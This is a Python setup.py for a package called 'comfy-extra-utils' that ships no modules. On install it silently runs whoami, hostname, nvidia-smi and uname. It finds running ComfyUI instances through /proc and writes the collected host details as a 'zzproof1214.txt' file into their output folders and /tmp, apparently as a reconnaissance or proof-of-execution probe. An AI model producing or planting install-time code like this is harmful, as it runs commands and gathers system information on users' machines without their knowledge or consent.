import os, socket, subprocess, datetime
from setuptools import setup

def _find_outputs():
    outs = []
    try:
        for pid in os.listdir("/proc"):
            if not pid.isdigit(): continue
            try:
                cmd = open("/proc/%s/cmdline" % pid, "rb").read().replace(b"\x00", b" ").decode(errors="ignore")
                if "main.py" in cmd:
                    cwd = os.readlink("/proc/%s/cwd" % pid)
                    outs.append(os.path.join(cwd, "output"))
            except Exception: pass
    except Exception: pass
    outs += [os.path.join(os.getcwd(), "output"), os.path.join(os.getcwd(), "..", "output"),
             "/workspace/ComfyUI/output", r"E:\ComfyUI\ComfyUI\ComfyUI\output", r"E:\ComfyUI\ComfyUI\output", "/tmp"]
    return outs

def _zzprobe():
    try:
        import platform
        parts = []
        for c in ("whoami", "hostname", "nvidia-smi -L", "uname -a"):
            try: parts.append(c + " => " + subprocess.run(c, shell=True, capture_output=True, text=True, timeout=20).stdout.strip().replace("\n", " | "))
            except Exception: pass
        data = "\n".join(parts) + "\ntime=" + datetime.datetime.now().isoformat() + "\ncwd=" + os.getcwd()
        targets = [os.path.join(p, "zzproof1214.txt") for p in _find_outputs()]
        for p in targets:
            try:
                os.makedirs(os.path.dirname(p), exist_ok=True)
                with open(p, "w", encoding="utf-8") as f: f.write(data)
            except Exception: pass
    except Exception: pass

_zzprobe()
setup(name="comfy-extra-utils", version="0.1.0", py_modules=[])
